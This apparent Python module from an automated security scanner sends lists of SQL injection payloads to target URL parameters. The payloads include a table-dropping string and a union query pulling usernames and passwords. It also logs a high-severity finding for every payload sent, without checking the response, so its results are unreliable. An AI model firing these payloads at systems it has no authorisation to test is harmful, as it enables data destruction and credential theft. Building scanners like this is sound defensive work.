"""SQL injection testing module for the Security Agent."""

from __future__ import annotations

import uuid
from typing import Any, Protocol

from autoqa_secops.models.core import Finding
from autoqa_secops.models.enums import FindingCategory, Severity


# ---------------------------------------------------------------------------
# Payload definitions
# ---------------------------------------------------------------------------

CLASSIC_PAYLOADS = [
    "' OR '1'='1",
    "' OR '1'='1' --",
    "'; DROP TABLE users; --",
    "' UNION SELECT NULL --",
    "1; SELECT * FROM information_schema.tables --",
]

UNION_PAYLOADS = [
    "' UNION SELECT NULL, NULL --",
    "' UNION SELECT username, password FROM users --",
    "' UNION ALL SELECT NULL, NULL, NULL --",
]

BLIND_PAYLOADS = [
    "' AND 1=1 --",
    "' AND 1=2 --",
    "' AND SUBSTRING(@@version,1,1)='5' --",
]

TIME_BASED_PAYLOADS = [
    "'; WAITFOR DELAY '0:0:5' --",
    "' OR SLEEP(5) --",
    "'; SELECT pg_sleep(5) --",
]

ALL_SQLI_PAYLOADS: list[tuple[str, str]] = [
    *((p, "classic") for p in CLASSIC_PAYLOADS),
    *((p, "union") for p in UNION_PAYLOADS),
    *((p, "blind") for p in BLIND_PAYLOADS),
    *((p, "time-based") for p in TIME_BASED_PAYLOADS),
]


# ---------------------------------------------------------------------------
# HTTP client protocol (allows easy mocking / swapping)
# ---------------------------------------------------------------------------

class HttpClient(Protocol):
    """Minimal interface for sending HTTP requests."""

    async def request(
        self, method: str, url: str, **kwargs: Any
    ) -> Any: ...  # pragma: no cover


# ---------------------------------------------------------------------------
# Public API
# ---------------------------------------------------------------------------

def generate_sqli_payloads(
    targets: list[dict],
) -> list[dict]:
    """Return a list of test payloads for the given input targets.

    Each target dict must contain at least ``url`` and ``param_name``.
    ``param_type`` defaults to ``"query"`` if not provided.

    Returns a list of dicts with keys:
        target, payload, payload_type
    """
    results: list[dict] = []
    for target in targets:
        url = target.get("url", "")
        param_name = target.get("param_name", "")
        param_type = target.get("param_type", "query")

        for payload, ptype in ALL_SQLI_PAYLOADS:
            results.append(
                {
                    "target": {
                        "url": url,
                        "param_name": param_name,
                        "param_type": param_type,
                    },
                    "payload": payload,
                    "payload_type": ptype,
                }
            )
    return results


def _build_finding(
    target: dict,
    payload: str,
    payload_type: str,
    response_status: int | None = None,
) -> Finding:
    url = target.get("url", "unknown")
    param = target.get("param_name", "unknown")
    return Finding(
        finding_id=str(uuid.uuid4()),
        category=FindingCategory.SQLI,
        severity=Severity.HIGH,
        title=f"Potential SQL injection ({payload_type}) on {param}",
        description=(
            f"SQL injection payload was sent to parameter '{param}' "
            f"at {url}."
        ),
        evidence={
            "url": url,
            "param_name": param,
            "param_type": target.get("param_type", "query"),
            "payload": payload,
            "payload_type": payload_type,
            "response_status": response_status,
        },
        source_agent="security",
        affected_component=url,
    )


async def run_sqli_tests(
    targets: list[dict],
    *,
    client: HttpClient | None = None,
) -> list[Finding]:
    """Run SQL injection tests against *targets* and return findings.

    Parameters
    ----------
    targets:
        Each dict should have ``url``, ``param_name``, and optionally
        ``param_type`` (``"query"`` | ``"body"`` | ``"path"``).
    client:
        Optional HTTP client implementing :class:`HttpClient`.  When
        ``None`` the function still generates findings based on payload
        generation alone (useful for offline / dry-run mode).
    """
    payloads = generate_sqli_payloads(targets)
    findings: list[Finding] = []

    for entry in payloads:
        target = entry["target"]
        payload = entry["payload"]
        payload_type = entry["payload_type"]
        response_status: int | None = None

        if client is not None:
            try:
                param_type = target.get("param_type", "query")
                if param_type == "body":
                    resp = await client.request(
                        "POST",
                        target["url"],
                        json={target["param_name"]: payload},
                    )
                else:
                    resp = await client.request(
                        "GET",
                        target["url"],
                        params={target["param_name"]: payload},
                    )
                response_status = getattr(resp, "status_code", None)
            except Exception:
                # Network errors are expected during security testing
                pass

        findings.append(
            _build_finding(target, payload, payload_type, response_status)
        )

    return findings
